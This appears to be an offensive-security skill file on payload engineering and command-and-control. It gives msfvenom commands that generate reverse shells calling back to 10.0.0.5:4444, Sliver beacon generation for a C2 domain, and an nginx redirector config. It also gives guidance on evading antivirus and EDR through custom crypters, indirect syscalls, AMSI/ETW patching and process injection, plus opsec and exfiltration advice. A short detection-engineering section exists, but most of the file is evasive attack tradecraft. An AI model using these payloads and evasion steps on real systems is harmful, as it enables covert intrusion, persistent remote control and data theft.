---
name: 25-payload-c2
description: Payload engineering and command-and-control — shellcode generation, encoders and loaders, process injection, AMSI/ETW bypass patterns, C2 profiles and redirectors, beacon opsec, and detection engineering for each technique.
domain: offensive-security
keywords: [payload, shellcode, c2, sliver, mythic, cobalt strike, beacon, amsi, etw, loader, redirector, evasion]
mitre: [T1027, T1055, T1105, T1071, T1090, T1562]
---

# Payload Engineering & C2

A payload is a delivery mechanism plus an execution primitive. Optimise for
reliability and detection avoidance, not for novelty.

## 1. Payload pipeline

```
shellcode → encoder → loader → stager → C2 channel → post-exploitation
```

Each stage has its own detection surface. Test each independently in a lab
with the target EDR enabled.

## 2. Shellcode generation

```bash
# Windows x64 reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f raw -o shell.bin

# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f elf -o shell.elf

# Verify
ndisasm -b 64 shell.bin | head
```

Prefer staged payloads only when bandwidth is constrained; staged beacons
create more network events.

## 3. Encoders and crypters

- `shikata_ga_nai` is signatured — do not rely on it.
- Custom XOR/AES with a per-build key and a small stub.
- Syscall indirect techniques (`Hell's Gate`, `Halo's Gate`, `FreshyCalls`).
- Sleep obfuscation: `Ekko`, `Foliage`, `Cronos`.
- String and API hashing; resolve imports at runtime.

Always check the build against a current AV/EDR before deployment.

## 4. Injection primitives

| Technique | API | Detection |
|---|---|---|
| CreateRemoteThread | `VirtualAllocEx` + `CreateRemoteThread` | Remote thread creation |
| APC injection | `QueueUserAPC` | APC queue telemetry |
| Process hollowing | `CreateProcess(SUSPENDED)` + `WriteProcessMemory` | Image mismatch |
| Early bird | APC before entry point | Same |
| Thread hijacking | `SuspendThread` + `SetThreadContext` | Context change |
| Callback injection | `EnumWindows`/`EnumFonts` | Callback anomaly |
| Module stomping | Overwrite a legitimate DLL section | Section integrity |

Cross-process injection creates high-fidelity events; prefer same-process
execution (e.g. a beacon that runs in the target process) when possible.

## 5. AMSI / ETW

- AMSI: patch `AmsiScanBuffer` in memory, or use a hardware breakpoint.
- ETW: patch `EtwEventWrite`, or disable the provider via the registry.
- .NET: `Assembly.Load` with a custom `AppDomain` resolver.
- PowerShell: `$ExecutionContext.SessionState` and constrained language mode
  are the controls to test.

Detection: memory integrity checks, `AmsiScanBuffer` page protection changes,
ETW provider state changes.

## 6. C2 frameworks

```bash
# Sliver
sliver > generate --mtls c2.example.com --os windows --arch amd64 --save beacon.exe
sliver > mtls --lhost 0.0.0.0 --lport 8888
sliver > profiles new --profile beacon.yaml

# Mythic
sudo ./mythic-cli install github https://github.com/its-a-feature/Mythic
```

Profile checklist:

- Jitter 20–40%, sleep 60s+, no fixed interval.
- Malleable profile matching a legitimate SaaS API.
- Domain fronting only if the CDN provider allows it.
- Redirector: Nginx `proxy_pass` with an allowlist for the team's IPs.
- Kill date and a single-use implant per host.

## 7. Redirectors

```nginx
server {
  listen 443 ssl http2;
  server_name cdn.example.com;
  ssl_certificate /etc/letsencrypt/live/cdn.example.com/fullchain.pem;
  ssl_certificate_key /etc/letsencrypt/live/cdn.example.com/privkey.pem;

  location /api/v2/telemetry {
    proxy_pass https://teamserver.internal:443;
    proxy_ssl_verify off;
    proxy_set_header Host $host;
  }

  location / {
    return 302 https://legitimate-site.example;
  }
}
```

## 8. Detection engineering

For every technique, write the detection:

- Sysmon: Event ID 1, 8, 10, 25.
- Windows Security: 4688 with command line, 4624/4625, 4672.
- Network: JA3/JA4, beacon interval analysis, DNS entropy.
- EDR: memory protection changes, cross-process writes, unsigned modules.

Deliver a Sigma rule per technique.

## 9. OpSec

- Never reuse infrastructure across engagements.
- Separate staging, redirector, and teamserver providers.
- Encrypt and compress before exfil.
- Clean up: remove services, scheduled tasks, and uploaded binaries.
- Document every build hash and C2 domain for the report.
